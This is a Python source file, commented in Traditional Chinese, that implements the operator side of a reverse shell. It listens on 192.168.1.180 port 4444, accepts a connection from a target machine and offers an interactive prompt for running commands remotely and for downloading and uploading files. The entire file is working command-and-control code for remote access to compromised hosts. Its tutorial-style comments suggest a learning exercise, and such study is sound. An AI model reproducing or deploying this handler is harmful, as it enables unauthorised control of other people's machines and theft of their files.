import socket, json, os


#傳送命令的function
def reliable_send(data):
    #轉換資料格式為json
    json_data = json.dumps(data)
    tar.send(json_data.encode('utf-8'))

def reliable_receive():
    #接收目標機器的資料
    json_data = ''
    while True:
        try:
            #從 JSON 檔案讀取資料，並轉換回 Python 物件。
            #取1024個字節
            json_data = json_data + tar.recv(1024).decode('utf-8').rstrip()
            return json.loads(json_data)
        except ValueError:
            continue


def download_file(file_name):
    f = open(file_name, "wb")
    #如果該socket的連線時間超過2秒就中斷的意思
    #這樣可以避免連線一直掛起，影響後續的程式執行
    tar.settimeout(2) 
    chunk = tar.recv(1024)
    while chunk:
        f.write(chunk)
        try:
            chunk = tar.recv(1024)
        except socket.timeout as e:
            break   
    tar.settimeout(None) 
    f.close()

def upload_file(file_name):
    f = open(file_name, "rb")
    #.read()是讀取檔案或資料流的內容，並返回一個字串（str）或位元組（bytes），具體取決於開啟檔案的模式。
    tar.send(f.read())




def target_communication():
    while True:
        command = input('*Shell~ %s: ' %str(ip))
        #將command傳送給對方機器
        reliable_send(command)
        
        if command == "quit":
            break
        elif command[:3] == "cd ":
            pass
        elif command == "clear":
            os.system("clear")
        elif command[:8] == "download":
            download_file(command[9:])
        elif command[:6] == "upload":
            upload_file(command[7:])

        else:
            #接收對方傳來的資料打印出結果
            result = reliable_receive()
            print(result)






# AF_INT表示使用IPV4協議 SOCK_STREAM表示使用TCP
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

# 綁定server IP和PORT
sock.bind(('192.168.1.180', 4444))

print("[+] Listening on 192.168.1.180:4444")

#監聽回來建立的連結 最多5個
sock.listen(5)

#接收回來 對方的socket物件 跟 IPAddress
tar, ip= sock.accept()

print("[+] Accepted connection from " + str(ip))

target_communication()

# tar代表和特定客戶端的專屬通訊通道，用來 recv() 接收訊息，或 send() 發送訊息。
# 每次有新客戶端來訪，accept() 都會創造一個新的 tar，所以不同客戶端不會互相干擾。
